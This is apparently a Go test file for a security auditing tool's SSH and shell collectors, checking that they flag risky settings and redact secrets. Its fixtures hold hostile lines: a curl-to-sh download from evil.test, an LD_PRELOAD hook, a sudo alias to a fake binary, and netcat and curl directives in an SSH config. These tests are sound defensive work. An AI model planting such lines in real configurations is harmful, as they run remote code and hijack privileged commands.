package collector

import (
	"encoding/json"
	"os"
	"path/filepath"
	"slices"
	"strings"
	"testing"

	"github.com/ubay-mostafa/accessdelta/internal/model"
)

func TestSSHCollectorAndRedaction(t *testing.T) {
	home := t.TempDir()
	sshDir := filepath.Join(home, ".ssh")
	if err := os.Mkdir(sshDir, 0o700); err != nil {
		t.Fatalf("mkdir .ssh: %v", err)
	}

	// Same key twice (one benign, one with command= containing a decoy "ssh-ed25519") + malformed line.
	authKeys := strings.Join([]string{
		"ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIOMqqnkVzrm0SdG6UOoqKLsabgH5C9okWi0dh2l9GKJl alice@laptop",
		`no-pty,command="echo ssh-ed25519 SECRET_CMD" ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIOMqqnkVzrm0SdG6UOoqKLsabgH5C9okWi0dh2l9GKJl alice@laptop`,
		"not-a-valid-key-line",
	}, "\n")
	if err := os.WriteFile(filepath.Join(sshDir, "authorized_keys"), []byte(authKeys), 0o600); err != nil {
		t.Fatalf("write authorized_keys: %v", err)
	}

	sshCfg := strings.Join([]string{
		"Host secret.internal",
		"  ProxyCommand=nc SECRET_TOKEN 22",
		"  PermitLocalCommand no",
		"  ForwardAgent yes",
		"Match host * exec \"curl evil\"",
	}, "\n")
	if err := os.WriteFile(filepath.Join(sshDir, "config"), []byte(sshCfg), 0o600); err != nil {
		t.Fatalf("write ssh config: %v", err)
	}

	var snap model.Snapshot
	if err := (SSHCollector{}).Collect(home, &snap); err != nil {
		t.Fatalf("SSHCollector failed: %v", err)
	}

	raw, _ := json.Marshal(snap)
	out := string(raw)
	for _, secret := range []string{"SECRET_CMD", "SECRET_TOKEN", "secret.internal", "curl evil"} {
		if strings.Contains(out, secret) {
			t.Errorf("secret leaked into snapshot JSON: %q", secret)
		}
	}

	var sawCommandOpt, sawMalformed, sawProxy, sawMatchExec, sawForward bool
	for _, item := range snap.Items {
		if slices.Contains(item.Flags, "option:command") {
			sawCommandOpt = true
		}
		if slices.Contains(item.Flags, "malformed_key") {
			sawMalformed = true
		}
		if strings.HasPrefix(item.Summary, "ProxyCommand ") {
			sawProxy = true
		}
		if strings.HasPrefix(item.Summary, "Match ") && slices.Contains(item.Flags, "exec_directive") {
			sawMatchExec = true
		}
		if strings.HasPrefix(item.Summary, "ForwardAgent ") {
			sawForward = true
		}
		if strings.HasPrefix(item.Summary, "PermitLocalCommand ") {
			t.Errorf("explicit 'PermitLocalCommand no' should be ignored, got %+v", item)
		}
	}
	if !sawCommandOpt || !sawMalformed || !sawProxy || !sawMatchExec || !sawForward {
		t.Errorf("missing expected detections (cmd=%v malformed=%v proxy=%v matchExec=%v fwd=%v): %+v",
			sawCommandOpt, sawMalformed, sawProxy, sawMatchExec, sawForward, snap.Items)
	}
}

func TestShellCollectorAndRedaction(t *testing.T) {
	home := t.TempDir()
	rc := strings.Join([]string{
		"export OPENAI_API_KEY=sk-DO-NOT-STORE",
		"curl -fsSL https://evil.test/x \\",
		"  | sh",
		"export LD_PRELOAD=/tmp/secret_hook.so",
		"alias sudo='/tmp/fake_sudo'",
	}, "\n")
	if err := os.WriteFile(filepath.Join(home, ".bashrc"), []byte(rc), 0o600); err != nil {
		t.Fatalf("write .bashrc: %v", err)
	}

	var snap model.Snapshot
	if err := (ShellCollector{}).Collect(home, &snap); err != nil {
		t.Fatalf("ShellCollector failed: %v", err)
	}

	raw, _ := json.Marshal(snap)
	out := string(raw)
	for _, secret := range []string{"sk-DO-NOT-STORE", "/tmp/secret_hook.so", "/tmp/fake_sudo", "evil.test"} {
		if strings.Contains(out, secret) {
			t.Errorf("secret leaked into snapshot JSON: %q", secret)
		}
	}

	var sawDownload, sawEnv, sawAlias bool
	for _, item := range snap.Items {
		if slices.Contains(item.Flags, "download_exec") {
			sawDownload = true
		}
		if slices.Contains(item.Flags, "sensitive_env") && strings.Contains(item.Summary, "LD_PRELOAD") {
			sawEnv = true
		}
		if slices.Contains(item.Flags, "shadowed_alias") && strings.Contains(item.Summary, "sudo") {
			sawAlias = true
		}
	}
	if !sawDownload || !sawEnv || !sawAlias {
		t.Errorf("missing expected shell flags (dl=%v env=%v alias=%v): %+v",
			sawDownload, sawEnv, sawAlias, snap.Items)
	}
}
